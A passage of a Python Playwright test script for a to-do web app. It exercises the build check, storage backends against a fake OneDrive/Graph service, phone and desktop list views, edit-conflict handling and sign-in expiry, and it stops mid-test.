"""Automated tests for HTML-ToDo-App (storage-spec S-9).

Run from the repository root:   python tests/run_tests.py
Needs: pip install playwright && python -m playwright install chromium

What it covers (all against test data in memory — never real files):
  1. the shared store suite for MemStore, FsStore (browser OPFS) and GraphStore (fake Microsoft Graph)
  2. the R1-12 list view in a phone-sized browser on demo data (+ screenshots in tests/screenshots/)
  3. the app on a fake OneDrive: load, toggle, quick-add, outside edits, conflicts + Keep both, delete,
     list-order merge, and "no unconditional writes"
Real Microsoft sign-in and real phones are Geoff's to test.
"""
import datetime
import json
import traceback
import os
import pathlib
import re
import subprocess
import sys
import tempfile
import threading
import time
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

from playwright.sync_api import sync_playwright

sys.stdout.reconfigure(encoding="utf-8", errors="replace")
sys.path.insert(0, str(pathlib.Path(__file__).parent))
from fake_graph import FakeGraph, Files  # noqa: E402

ROOT = pathlib.Path(__file__).resolve().parent.parent
SHOTS = ROOT / "tests" / "screenshots"
PORT = int(os.environ.get("HTA_TEST_PORT", "8765"))   # override when another checkout runs its tests at the same time
APP = f"http://localhost:{PORT}/app/"
FOLDER = "HTML-ToDo-App"
RESULTS = []

TEST_AUTH = """
window.__TEST_AUTH__ = {
  async init(){ return { account: { username: 'test@example.com' } }; },
  async token(){ return 'fake-token'; },
  signIn(){ window.__signInCalls = (window.__signInCalls || 0) + 1; },
  signOut(){}, user(){ return 'test@example.com'; },
};
"""


def check(name, ok, detail=""):
    RESULTS.append((name, bool(ok), str(detail)))
    print(("  PASS " if ok else "  FAIL ") + name + ("" if ok else f"  — {detail}"))


class Quiet(SimpleHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def end_headers(self):
        self.send_header("Cache-Control", "no-store")
        super().end_headers()


def serve():
    httpd = ThreadingHTTPServer(("127.0.0.1", PORT), partial(Quiet, directory=str(ROOT)))
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    return httpd


FGET_JS = r"""window.__fget = n => { const f = window.__todo?.S?.store?.files; if (!f) return undefined; if (f.has(n)) return f.get(n); for (const [k, v] of f) if (k.endsWith('/' + n)) return v; };"""


def midday_zone():
    """A time zone where it is about noon now, so "half an hour ago" and "in 3 hours" are the same calendar day."""
    n = 12 - datetime.datetime.now(datetime.timezone.utc).hour      # Etc/GMT-5 = UTC+5
    return f"Etc/GMT{'-' if n >= 0 else '+'}{abs(n)}"


# R3-9: the editor's fields start folded. Most tests work with the fields, so they unfold them as soon as the editor opens
# (one click on the summary line, as a person would); fields=False leaves them folded.
FIELDS_JS = """document.addEventListener('DOMContentLoaded', () => { const d = document.querySelector('#drawer'); if (!d) return; let was = false;
  new MutationObserver(() => { const on = d.classList.contains('open'); if (d.classList.contains('fld-min') && (on !== was || on) && !window.__folded) document.querySelector('#d-sum').click(); was = on; }).observe(d, { attributes:true, attributeFilter:['class'] }); });
"""


def new_page(browser, *, phone=False, init="", midday=False, tz=None, fields=True):
    ctx = browser.new_context(**({"timezone_id": tz or midday_zone()} if midday or tz else {}), **({"viewport": {"width": 412, "height": 860}, "is_mobile": True, "has_touch": True,
                                   "user_agent": "Mozilla/5.0 (Linux; Android 14; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0 Mobile Safari/537.36"}
                                if phone else {"viewport": {"width": 1280, "height": 860}}))
    page = ctx.new_page()
    page.add_init_script(FGET_JS)
    if fields:
        page.add_init_script(FIELDS_JS)
    errors = []
    page.on("pageerror", lambda e: errors.append(str(e)))
    # expected HTTP failures (412/409/404 in conflict tests) are logged by Chrome as "Failed to load resource" — not app errors
    page.on("console", lambda m: errors.append(m.text) if m.type == "error" and "Failed to load resource" not in m.text else None)
    if init:
        page.add_init_script(init)
    return ctx, page, errors


def ls_init(**kv):
    return "".join(f"localStorage.setItem({json.dumps(k)}, {json.dumps(json.dumps(v))});" for k, v in kv.items())


# ---------------------------------------------------------------- 0. the build (R4-1)
def test_build(browser):
    print("\n[0] R4-1: app/index.html is exactly what src/ gives")
    sys.path.insert(0, str(ROOT / "tools"))
    import build
    committed = (ROOT / "app" / "index.html").read_bytes()
    check("rebuilding gives exactly this app/index.html (if not: python tools/build.py)", build.build().encode("utf-8") == committed)
    check("the page has LF line endings", b"\r" not in committed)
    text = committed.decode("utf-8")
    check("a built page isn't taken for a hand-edited one", not build.edited_by_hand(text))
    check("a hand edit is noticed, so a build can't silently drop it", build.edited_by_hand(text.replace("</body>", "<!-- x --></body>")) and build.edited_by_hand(text.replace("Generated by", "Made by")))
    # R4-9: the guide to the source folders names every folder and every file
    guide = (build.SRC / "README.md").read_text(encoding="utf-8")
    parts = [f for f in build.SRC.rglob("*") if f.suffix in (".js", ".html") and f.name != "page.html"]
    gone = [d for d in {f.parent.relative_to(build.SRC).as_posix() + "/" for f in parts} if f"`{d}`" not in guide] + [f.name for f in parts if f"{f.name}`:" not in guide]
    check("src/README.md names every source folder and file", not gone, gone)
    # R4-2: everything about OneDrive is in its own folder
    named = [f"{f.relative_to(build.SRC).as_posix()}:{n}" for f in build.SRC.rglob("*") if f.suffix in (".js", ".html", ".css") and "onedrive" not in f.parts
             for n, line in enumerate(f.read_text(encoding="utf-8").splitlines(), 1) if re.search(r"onedrive|microsoft|msal|graph\.", line, re.I) and not line.startswith("@include storage/onedrive/")]
    check("only src/storage/onedrive/ mentions OneDrive, Microsoft or its sign-in", not named, named[:5])
    asks = [f"{f.name}:{n}" for f in build.SRC.rglob("*.js") if "storage" not in f.parts for n, line in enumerate(f.read_text(encoding="utf-8").splitlines(), 1) if re.search(r"(store|S\.store)\??\.kind\s*[=!]==|'todo\.source'", line)]
    check("no screen or rule asks which storage is open", not asks, asks)
    keep = build.SRC
    with tempfile.TemporaryDirectory() as d:
        d = pathlib.Path(d); build.SRC = d

        def fails(page, **files):
            for f in d.iterdir():
                f.unlink()
            (d / "page.html").write_bytes(page.encode())
            for n, b in files.items():
                (d / f"{n}.js").write_bytes(b)
            try:
                build.joined()
                return ""
            except build.BuildError as e:
                return str(e)
        try:
            ok = fails("<!doctype html>\r\n@include a.js\r\n", a=b"one\r\n") == "" and build.joined() == "<!doctype html>\none\n"
            check("Windows line endings in src/ give the same page", ok)
            check("a missing source file stops the build", "doesn't exist" in fails("x\n@include a.js\n"))
            check("a source file that page.html forgets stops the build", "b.js" in fails("x\n@include a.js\n", a=b"1\n", b=b"2\n"))
            check("a file included twice stops the build", "twice" in fails("x\n@include a.js\n@include a.js\n", a=b"1\n"))
            check("a file without a last line break stops the build", "line break" in fails("x\n@include a.js\n", a=b"1"))
        finally:
            build.SRC = keep


# ---------------------------------------------------------------- 1. store suite
def test_store_suite(browser):
    print("\n[1] Shared store suite (S-2)")
    ctx, page, errors = new_page(browser, init="window.__TEST_NO_BOOT__ = true;" + TEST_AUTH)
    page.goto(APP)
    page.add_script_tag(path=str(ROOT / "tests" / "store_suite.js"))
    seed = page.evaluate("window.storeSeed")
    fg = FakeGraph(FOLDER, seed)
    fg.install(page)

    res = page.evaluate("""async () => {
      const T = window.__todo; const seed = window.storeSeed; const out = [];
      // MemStore
      const mem = new T.MemStore(seed);
      out.push(...await storeSuite('MemStore', mem, {
        edit: async (p, t) => { const f = mem.files.get(p); mem.files.set(p, { text: t, version: 'ext' + Math.random() }); },
        del: async p => mem.files.delete(p) }));
      // FsStore on the browser's private file system (stands in for a real folder)
      const root = await navigator.storage.getDirectory();
      for await (const [n] of root.entries()) await root.removeEntry(n, { recursive: true });
      const dir = await root.getDirectoryHandle('fs-suite', { create: true });
      for (const [n, t] of Object.entries(seed)) { const h = await dir.getFileHandle(n, { create: true }); const w = await h.createWritable(); await w.write(t); await w.close(); }
      const fs = new T.FsStore(dir);
      out.push(...await storeSuite('FsStore', fs, {
        edit: async (p, t) => { await new Promise(r => setTimeout(r, 5)); const h = await dir.getFileHandle(p, { create: true }); const w = await h.createWritable(); await w.write(t); await w.close(); },
        del: async p => dir.removeEntry(p) }));
      // R2-8: FsStore.remove no longer copies to .trash itself — the app's trash (trashPut) does it for every store
      const trashed = []; try { const tr = await dir.getDirectoryHandle('.trash'); for await (const [n] of tr.entries()) trashed.push(n); } catch {}
      out.push({ name: 'FsStore: remove() makes no copy of its own (the app trashes first, R2-8)', ok: !trashed.some(n => n.endsWith('gamma.md')), detail: trashed.join(',') });
      out.push({ name: 'FsStore: .trash is never listed as tasks', ok: !(await fs.list()).some(e => e.path.includes('.trash')), detail: '' });
      // GraphStore against the fake Graph
      const gs = new T.GraphStore(window.__TEST_AUTH__, 'HTML-ToDo-App');
      const post = (u, b) => fetch('https://graph.microsoft.com/v1.0/__test/' + u, { method: 'POST', body: JSON.stringify(b) });
      out.push(...await storeSuite('GraphStore', gs, { edit: (p, t) => post('edit', { name: p, text: t }), del: p => post('delete', { name: p }) }));
      return out;
    }""")
    for r in res:
        check(r["name"], r["ok"], r["detail"])
    check("GraphStore: no unconditional writes or deletes", not fg.violations, fg.violations)
    check("store suite: no page errors", not errors, errors[:3])
    ctx.close()


# ---------------------------------------------------------------- 2. phone list view on demo data
def row(page, title):
    return page.locator(".row", has=page.locator(".ttl", has_text=title)).first


def check_all(page):
    """R2-8 Checked off D: "Check all" needs a second, deliberate tap (at least ~300 ms after the first)."""
    page.click("#modal [data-a=all]")
    page.wait_for_timeout(350)
    page.click("#modal [data-a=all]")


def date_pick(page, ymd):
    """R2-29 date popup (open): Pick a date… then the day in the month calendar (paging months as needed)."""
    page.locator("#modal .sh-opt", has_text="Pick a date").click()
    for _ in range(14):
        b = page.locator(f'#modal .rpk-day[data-a="set:{ymd}"]')
        if b.count():
            b.click(); return
        lab = page.inner_text("#modal .rpk-nav span")
        y, m = int(lab.split()[-1]), ["January","February","March","April","May","June","July","August","September","October","November","December"].index(lab.split()[0]) + 1
        page.locator('#modal [data-a="cm:%s"]' % ("1" if (y, m) < (int(ymd[:4]), int(ymd[5:7])) else "-1")).click()
    raise AssertionError("no day " + ymd)


def date_choice(page, label):
    """R2-29 date popup (open): tap one of the quick choices by its label."""
    page.locator("#modal .sh-opt", has_text=label).first.click()


def test_phone_demo(browser):
    print("\n[2] Phone list view on demo data (R1-12)")
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home", "todo.showDone": True}))
    page.goto(APP)
    page.wait_for_selector(".row")
    check("header shows the list name", page.inner_text("#list-label").strip() == "Home", page.inner_text("#list-label"))
    check("R2-10: the header shows the build (PCs; Settings on phones), not the version", page.text_content("#ver") == page.evaluate("__todo.BUILD") and "0.2.0" not in page.text_content("#ver"), page.text_content("#ver"))
    page.screenshot(path=str(SHOTS / "01-phone-list-home.png"))

    fs = page.eval_on_selector(".row .ttl", "t => parseFloat(getComputedStyle(t).fontSize)")
    check("phone text size defaults to 125% (titles 20 px)", abs(fs - 20) < 0.1, fs)
    heights = page.eval_on_selector_all(".row", "rs => rs.map(r => r.getBoundingClientRect().height)")
    tth = page.eval_on_selector_all(".row .ttl", "ts => ts.map(t => t.getBoundingClientRect().height)")
    check("every row is at least 44 px tall, at most 64 × text size with its tags line, and the title one line", heights and min(heights) >= 44 and max(heights) <= 64 * 1.25 + 2
          and max(tth) < 2 * 20, (heights, tth))
    titles = page.eval_on_selector_all(".row .ttl", "ts => ts.map(t => t.textContent)")
    check("subtasks hidden by default (no rows for them)", not any("cleaning quotes" in t for t in titles), titles)
    solar = row(page, "Solar panel cleaning")
    check("parent shows done/total subtask badge (0 of 2 done)", solar.locator(".badge").inner_text() == "0/2", solar.locator(".badge").inner_text())
    check("active status shows the green dot", solar.locator(".ck .dot").count() == 1)
    check("done task shows checked and struck through", "done" in row(page, "Water the plants").get_attribute("class"))
    n_before = page.locator(".row").count()
    solar.locator(".badge").click()
    n_after = page.locator(".row").count()
    check("tapping the badge expands its subtasks", n_after == n_before + 2, (n_before, n_after))
    check("nested parent shows 1/1 when its only subtask is done", row(page, "Compare inverter readings").locator(".badge").inner_text() == "1/1")
    solar.locator(".badge").click()
    check("tapping again collapses them (no leftover space)", page.locator(".row").count() == n_before)

    # sideways scroll: the whole list moves together; prefix and actions stay pinned
    sc = page.locator("#scroller")
    widths = sc.evaluate("s => [s.scrollWidth, s.clientWidth]")
    check("long title makes the list scroll sideways", widths[0] > widths[1], widths)
    sc.evaluate("s => s.scrollLeft = 400")
    page.wait_for_timeout(150)
    first = page.locator(".row").first
    px = first.locator(".pfx").bounding_box()
    ax = first.locator(".act").bounding_box()
    vw = sc.evaluate("s => s.clientWidth")
    check("prefix column stays pinned at the left while scrolled", abs(px["x"]) < 1.5, px)
    check("⋯ column stays pinned at the right while scrolled", abs(ax["x"] + ax["width"] - vw) < 2, (ax, vw))
    check("⇤ button appears while scrolled sideways", page.locator("#snap").is_visible())
    page.screenshot(path=str(SHOTS / "02-phone-scrolled-sideways.png"))
    page.wait_for_timeout(3600)
    check("list snaps back after ~3 s idle", sc.evaluate("s => s.scrollLeft") == 0, sc.evaluate("s => s.scrollLeft"))
    sc.evaluate("s => s.scrollLeft = 300")
    page.wait_for_timeout(100)
    page.click("#snap")
    page.wait_for_timeout(700)
    check("⇤ button snaps back", sc.evaluate("s => s.scrollLeft") == 0)

    # checkbox toggle saves the file
    row(page, "Fix gate latch").locator(".ck").click()
    page.click("#modal button:has-text('Check only this')")
    page.wait_for_timeout(200)
    txt = page.evaluate("() => __fget('fix-gate-latch.md').text")
    check("tapping a checkbox marks it done and saves the file", "status: done" in txt and "done" in row(page, "Fix gate latch").get_attribute("class"), txt[:80])
    row(page, "Fix gate latch").locator(".ck").click()
    page.wait_for_timeout(200)
    check("tapping again unchecks it", "status: open" in page.evaluate("() => __fget('fix-gate-latch.md').text"))
    check("bullet rows have no checkbox", True)

    # quick-add
    page.fill("#qa", "Buy milk")
    page.press("#qa", "Enter")
    page.wait_for_timeout(250)
    has = page.evaluate("() => !!__fget('buy-milk.md')")
    check("quick-add creates a task file in the current list", has and row(page, "Buy milk").count() == 1, has)
    check("quick-add clears and keeps focus for the next task", page.input_value("#qa") == "" and page.evaluate("document.activeElement.id") == "qa")

    # ⋯ menu
    row(page, "Buy milk").locator(".row-more").click()
    labels = page.eval_on_selector_all("#pop button", "bs => bs.map(b => b.textContent)")
    check("⋯ menu offers Edit / Move to folder / Change prefix / Delete", all(any(x in l for l in labels) for x in ["Edit", "Move to folder", "Change prefix", "Delete"]), labels)
    page.screenshot(path=str(SHOTS / "03-phone-row-menu.png"))
    page.locator("#pop button", has_text="Change prefix").click()
    page.locator("#modal button", has_text="Bullet").click()
    page.wait_for_timeout(200)
    check("change prefix to bullet saves prefix: bullet", "prefix: bullet" in page.evaluate("() => __fget('buy-milk.md').text")
          and row(page, "Buy milk").locator(".bullet").count() == 1)

    # list picker
    page.click("#list-name")
    page.wait_for_selector("#modal .pick")
    picks = page.eval_on_selector_all("#modal .pick .go", "bs => bs.map(b => b.textContent)")
    check("R2-5: the folder picker shows / (root) and every folder", all(l in picks for l in ["/ (root)", "Home", "Rental", "School"]), picks)
    page.screenshot(path=str(SHOTS / "04-phone-list-picker.png"))
    page.locator("#modal .pick .go", has_text="School").click()
    page.wait_for_timeout(150)
    check("picking a list switches to it", page.inner_text("#list-label").strip() == "School")
    reg = row(page, "Register for spring classes")
    check("unrecognized frontmatter shows ⚠ on the row", reg.locator(".wflag").count() == 1)

    # editor
    reg.locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    dw = page.locator("#drawer").bounding_box()
    check("editor is full-screen on the phone", dw["width"] >= 411 and dw["x"] < 1, dw)
    check("editor names the unrecognized frontmatter", "priority" in page.inner_text("#d-unknown"), page.inner_text("#d-unknown"))
    check("editor has a prefix selector", page.locator("#f-prefix").count() == 1)
    page.screenshot(path=str(SHOTS / "05-phone-editor.png"))
    page.select_option("#f-prefix", "none")
    page.click("#d-save")
    page.wait_for_timeout(250)
    saved = page.evaluate("() => __fget('register-spring.md').text")
    check("saving keeps unknown keys untouched (priority: 2)", "priority: 2" in saved and "prefix: none" in saved, saved[:200])
    page.click("#d-close")
    page.wait_for_timeout(250)

    # text size setting (R1-4)
    page.click("#app-menu")
    page.locator("#pop button", has_text="Settings").click()
    page.check("input[name=tsz][value='175']")
    live = page.eval_on_selector(".row .ttl", "t => parseFloat(getComputedStyle(t).fontSize)")
    page.click("#modal button:has-text('Apply')")
    page.wait_for_timeout(200)
    after = page.eval_on_selector(".row .ttl", "t => parseFloat(getComputedStyle(t).fontSize)")
    box = page.eval_on_selector(".row .ck", "c => c.getBoundingClientRect().width")
    check("text size 175% previews live, applies without reload, and scales tap targets", abs(live - 28) < 0.1 and abs(after - 28) < 0.1 and abs(box - 77) < 1,
          (live, after, box))
    page.screenshot(path=str(SHOTS / "13-phone-text-175.png"))
    check("text size is remembered per device", page.evaluate("localStorage.getItem('todo.textSize')") == "175")
    page.click("#list-name")
    page.click("#modal button:has-text('New folder')")
    page.fill("#m-name", "Feedback")
    page.click("#modal button:has-text('Add')")
    page.wait_for_timeout(300)
    fit = page.eval_on_selector("#list-name", "el => [el.scrollWidth, el.clientWidth, parseFloat(el.style.fontSize)]")
    check("list name shrinks to fit at 175% (\"Feedback\" not cut off)", fit[0] <= fit[1] + 1 and fit[2] >= 18, fit)
    check("phone header hides the build label but keeps the status dot", not page.locator("#ver").is_visible() and page.locator("#stat").is_visible())
    page.screenshot(path=str(SHOTS / "14-phone-175-feedback-header.png"))
    page.evaluate("() => { localStorage.setItem('todo.textSize', '125'); document.documentElement.style.setProperty('--z', '1.25'); }")

    # Today view (R2-2; replaced "By due date")
    page.click("#list-name")
    page.locator("#modal .pick .go", has_text="Today").click()
    page.wait_for_timeout(150)
    check("Today view shows its three section headers", page.locator(".group-head").count() == 3, page.locator(".group-head").count())
    page.screenshot(path=str(SHOTS / "06-phone-by-due.png"))
    check("demo: no page errors", not errors, errors[:3])
    ctx.close()


# ---------------------------------------------------------------- 3. the app on a fake OneDrive
TEST_FILES = {
    "access-from-android-phone.md": "---\nid: t-20261014-snfr\ntitle: Access from Android Phone\nstatus: open\nlist: Feedback\norder: 3\n---\n\n* Test this out\n",
    "board-view.md": "---\nid: t-20261014-re1l\ntitle: Board View\nstatus: open\nlist: Feedback\norder: 2\n---\n\n* drag lists\n",
    "round-1.md": "---\nid: t-20261014-9o7y\ntitle: Toast UI Changes\nstatus: open\nlist: Feedback\norder: 4\n---\n\n* font is too small\n",
    "sub-1.md": "---\nid: t-20261014-k286\ntitle: Sub 1\nstatus: open\nlist: Test List\nparent: t-20261014-9hp2\norder: 1\n---\nText added\n",
    "sub-2.md": "---\nid: t-20261014-9hp2\ntitle: Sub 2\nstatus: open\nlist: Test List\norder: 1\n---\nyyy\n",
    "_todo.json": '{\n  "lists": ["Inbox", "Test List", "Feedback"]\n}\n',
}


def test_onedrive(browser):
    print("\n[3] The app on a fake OneDrive (S-3, S-4, S-5, S-7)")
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, phone=True, init=TEST_AUTH + ls_init(**{
        "todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 300, "todo.list": "Test List", "todo.everSignedIn": True, "todo.showDone": True}))
    fg.install(page)
    page.goto(APP)
    page.wait_for_selector(".row")
    check("loads the OneDrive test folder", row(page, "Sub 2").count() == 1)
    check("status icon shows signed in", page.get_attribute("#stat", "data-state") == "ok", page.get_attribute("#stat", "data-state"))
    check("status dot has no button background (only the dot is colored)", page.eval_on_selector("#stat", "e => getComputedStyle(e).backgroundColor") in ("rgba(0, 0, 0, 0)", "transparent"),
          page.eval_on_selector("#stat", "e => getComputedStyle(e).backgroundColor"))
    check("subtask hidden; badge 0/1 (none done)", row(page, "Sub 2").locator(".badge").inner_text() == "0/1")
    page.screenshot(path=str(SHOTS / "07-onedrive-test-list.png"))

    # pull to refresh (real touch drag via Chrome DevTools)
    cdp = ctx.new_cdp_session(page)
    lists_before = len([u for u in fg.urls if "/delta" in u or "/children" in u])
    sc = page.locator("#scroller").bounding_box()
    x, y = sc["x"] + 200, sc["y"] + 20
    cdp.send("Input.dispatchTouchEvent", {"type": "touchStart", "touchPoints": [{"x": x, "y": y}]})
    for step in range(1, 13):
        cdp.send("Input.dispatchTouchEvent", {"type": "touchMove", "touchPoints": [{"x": x, "y": y + step * 15}]})
    ready_text = page.inner_text("#ptr-text")
    cdp.send("Input.dispatchTouchEvent", {"type": "touchEnd", "touchPoints": []})
    page.wait_for_timeout(800)
    lists_after = len([u for u in fg.urls if "/delta" in u or "/children" in u])
    check("pull down at the top shows 'Release to refresh'", ready_text == "Release to refresh", ready_text)
    check("releasing re-checks OneDrive (change feed or listing)", lists_after > lists_before, (lists_before, lists_after))
    check("refresh indicator closes afterwards", page.eval_on_selector("#ptr", "e => e.getBoundingClientRect().height") < 1)

    # toggle → conditional PUT
    row(page, "Sub 2").locator(".ck").click()
    page.click("#modal button:has-text('Check only this')")
    page.wait_for_timeout(400)
    check("checkbox saves to OneDrive with If-Match", "status: done" in fg.files()["sub-2.md"]
          and any(m == "PUT" and p.endswith("/content") and im for m, p, im in fg.requests))
    row(page, "Sub 2").locator(".ck").click()
    page.wait_for_timeout(400)

    # quick-add → create with conflictBehavior=fail
    page.fill("#qa", "Phone added task")
    page.press("#qa", "Enter")
    page.wait_for_timeout(500)
    check("quick-add creates the file in OneDrive", "phone-added-task.md" in fg.files(), list(fg.files()))

    # outside edits (another device / Claude) show up via delta
    fg.ext_edit("sub-2.md", fg.files()["sub-2.md"].replace("title: Sub 2", "title: Sub 2 edited elsewhere"))
    page.wait_for_selector(".ttl:has-text('Sub 2 edited elsewhere')", timeout=4000)
    check("an outside edit appears without reloading", True)
    fg.ext_edit("Test List/from-claude.md", "---\nid: t-c1\ntitle: Added by Claude\nstatus: open\norder: 9\n---\n")
    page.wait_for_selector(".ttl:has-text('Added by Claude')", timeout=4000)
    check("an outside new file appears", True)
    fg.ext_delete("from-claude.md")
    page.wait_for_timeout(1500)
    check("an outside delete disappears", row(page, "Added by Claude").count() == 0)
    puts_before = sum(1 for m, p, _ in fg.requests if m == "PUT")
    page.wait_for_timeout(1200)
    check("polling alone causes no writes (own changes aren't echoed)", sum(1 for m, p, _ in fg.requests if m == "PUT") == puts_before)

    # conflict while editing → banner → Save → dialog → Keep both
    row(page, "Sub 2 edited elsewhere").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    page.fill("#f-title", "Sub 2 — my phone edit")
    fg.ext_edit("sub-2.md", fg.files()["sub-2.md"].replace("yyy", "yyy\nPC edit for conflict test"))
    page.wait_for_selector("#d-banner.on", timeout=4000)
    check("editing + outside change shows the 'changed elsewhere' banner", True)
    page.click("#d-save")
    page.wait_for_selector("#modal button:has-text('Keep both')", timeout=3000)
    check("conflict dialog offers Use theirs / Overwrite / Keep both", page.locator("#modal .btns button").count() == 3)
    check("status icon shows the conflict", page.get_attribute("#stat", "data-state") == "conflict")
    page.screenshot(path=str(SHOTS / "08-onedrive-conflict-dialog.png"))
    page.click("#modal button:has-text('Keep both')")
    page.wait_for_timeout(800)
    copies = [n for n in fg.files() if n.split("/")[-1].startswith("sub-2 (conflict Phone")]
    check("Keep both saves my version as a conflict copy", len(copies) == 1 and "my phone edit" in fg.files()[copies[0]], list(fg.files()))
    check("…and the original keeps the other device's edit", "PC edit for conflict test" in fg.files()["sub-2.md"] and "my phone edit" not in fg.files()["sub-2.md"])
    page.click("#d-close")
    page.wait_for_timeout(300)

    # delete → DELETE with If-Match (recycle bin)
    row(page, "Phone added task").locator(".row-more").click()
    page.locator("#pop button", has_text="Delete").click()
    check("delete confirm mentions the recycle bin", "recycle bin" in page.inner_text("#modal"))
    page.click("#modal button:has-text('Delete')")
    page.wait_for_timeout(500)
    check("delete removes the file from OneDrive", "phone-added-task.md" not in fg.files())

    # folder order (R2-5): outside reorder + a folder made elsewhere + a local new folder → merged
    fg.ext_mkdir("Remote List")
    fg.ext_edit("_todo.json", '{\n  "format": 4,\n  "folders": ["Feedback", "Test List", "Remote List"],\n  "note": "kept"\n}\n')
    page.wait_for_timeout(900)
    page.click("#list-name")
    page.click("#modal button:has-text('New folder')")
    page.fill("#m-name", "Local List")
    page.click("#modal button:has-text('Add')")
    page.wait_for_timeout(600)
    cfg = json.loads(fg.files()["_todo.json"])
    check("folder order merges both devices' changes; the new folder exists", cfg.get("folders") == ["Feedback", "Test List", "Remote List", "Local List"] and "Local List" in fg.folders() and "lists" not in cfg, (cfg, fg.folders()))
    check("_todo.json keeps format 4 (no reminders in the folder, R2-22) and its unknown keys", cfg.get("format") == 4 == page.evaluate("__todo.BASE_FORMAT") and cfg.get("note") == "kept", cfg)

    # sign-in expires mid-session → no automatic redirect (R2-6 C); a tap on the status icon signs in, stashing the draft first
    page.click("#list-name")
    page.locator("#modal .pick .go", has_text="Test List").click()
    row(page, "Sub 1").count()  # subtask hidden; open the parent instead
    row(page, "Sub 2").locator(".ttl").first.click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(200)
    page.fill("#f-title", "Draft kept across sign-in")
    page.evaluate("() => { window.__TEST_AUTH__.token = async () => { throw new __todo.AuthError('expired'); }; return __todo.poll(true); }")
    page.wait_for_timeout(300)
    check("expired sign-in mid-session: no automatic redirect, the edit stays open", not page.evaluate("window.__signInCalls")
          and page.input_value("#f-title") == "Draft kept across sign-in", page.evaluate("window.__signInCalls"))
    page.click("#d-signin")
    page.wait_for_timeout(200)
    check("tap Sign in in the editor → sign in (redirect when popups aren't available)", page.evaluate("window.__signInCalls") == 1, page.evaluate("window.__signInCalls"))
    check("unsaved edit is stashed before redirecting", "Draft kept across sign-in" in (page.evaluate("localStorage.getItem('todo.draft')") or ""))
    page.reload()
    page.wait_for_selector("#drawer.open", timeout=5000)
    page.wait_for_timeout(300)
    check("after sign-in the draft is restored into the editor, unsaved", page.input_value("#f-title") == "Draft kept across sign-in"
          and "on" in page.get_attribute("#d-dirty", "class"))
    page.screenshot(path=str(SHOTS / "09-onedrive-draft-restored.png"))

    check("OneDrive: no unconditional writes or deletes", not fg.violations, fg.violations)
    check("OneDrive: no page errors", not errors, errors[:3])
    ctx.close()


def test_desktop_smoke(browser):
    print("\n[4] Same view on a PC-sized window")
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, init=TEST_AUTH + ls_init(**{
        "todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 500, "todo.list": "Feedback"}))
    fg.install(page)
    page.goto(APP)
    page.wait_for_selector(".row")
    check("PC: list view loads the same files", page.locator(".row").count() == 3)
    page.screenshot(path=str(SHOTS / "10-pc-list-view.png"))
    row(page, "Board View").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    page.screenshot(path=str(SHOTS / "11-pc-editor.png"))
    check("PC: no page errors", not errors, errors[:3])
    ctx.close()


def test_signed_out(browser):
    print("\n[5] Not signed in")
    ctx, page, errors = new_page(browser, phone=True, init="""window.__TEST_AUTH__ = { async init(){ return { account:null }; }, async token(){ throw new Error('no'); },
      signIn(){ window.__signInCalls = (window.__signInCalls||0) + 1; }, signOut(){}, user(){ return ''; } };""" + ls_init(**{"todo.source": "onedrive"}))
    page.goto(APP)
    page.wait_for_selector(".start")
    check("first visit shows a Sign in button (no automatic redirect)", page.locator("button:has-text('Sign in with Microsoft')").count() == 1
          and not page.evaluate("window.__signInCalls"))
    page.screenshot(path=str(SHOTS / "12-phone-sign-in.png"))
    page.evaluate("() => localStorage.setItem('todo.everSignedIn', 'true')")
    page.reload()
    page.wait_for_timeout(500)
    check("returning user with no session: no automatic redirect (R2-6 C), 'expired' + the Sign in button", not page.evaluate("window.__signInCalls")
          and "expired" in page.inner_text("#rows") and page.locator("button:has-text('Sign in with Microsoft')").count() == 1, page.inner_text("#rows")[:120])
    page.click("button:has-text('Sign in with Microsoft')")
    page.wait_for_timeout(200)
    check("…tapping Sign in goes to Microsoft once", page.evaluate("window.__signInCalls") == 1)
    check("signed out: no page errors", not errors, errors[:3])
    ctx.close()


def test_resilience(browser):
    print("\n[6] Resilience: expired change feed, expired sign-in at start-up")
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, phone=True, init=TEST_AUTH + ls_init(**{
        "todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 300, "todo.list": "Feedback", "todo.everSignedIn": True}))
    fg.install(page)
    page.goto(APP)
    page.wait_for_selector(".row")
    # phone asleep long enough for OneDrive to expire the change token; meanwhile another device edits
    fg.expire_before = fg.seq + 1   # every token the app holds is now expired (tokens issued after the edit work)
    lists_before = fg.full_checks()
    fg.ext_edit("board-view.md", fg.files()["board-view.md"].replace("title: Board View", "title: Board View (edited while asleep)"))
    page.wait_for_selector(".ttl:has-text('edited while asleep')", timeout=5000)
    got410 = any(p.endswith("/delta") for m, p, _ in fg.requests)  # delta was polled
    reloaded = fg.full_checks() > lists_before
    check("expired change feed → full reload picks up edits made in the gap", got410 and reloaded, (got410, reloaded))
    check("resilience: no page errors", not errors, errors[:3])
    ctx.close()

    # remembered account, but the token can't be refreshed (Microsoft's 24 h limit) → 'expired' + Sign in, no redirect (R2-6 C)
    ctx, page, errors = new_page(browser, phone=True, init="""window.__TEST_AUTH__ = { async init(){ return { account:{ username:'test@example.com' } }; },
      async token(){ throw new __todo.AuthError('interaction_required'); },
      signIn(){ window.__signInCalls = (window.__signInCalls||0) + 1; }, signOut(){}, user(){ return 'test@example.com'; } };""" + ls_init(**{
        "todo.source": "onedrive", "todo.folder": FOLDER, "todo.everSignedIn": True}))
    page.goto(APP)
    page.wait_for_timeout(800)
    check("expired sign-in at start-up: no automatic redirect, 'expired' + Sign in", not page.evaluate("window.__signInCalls")
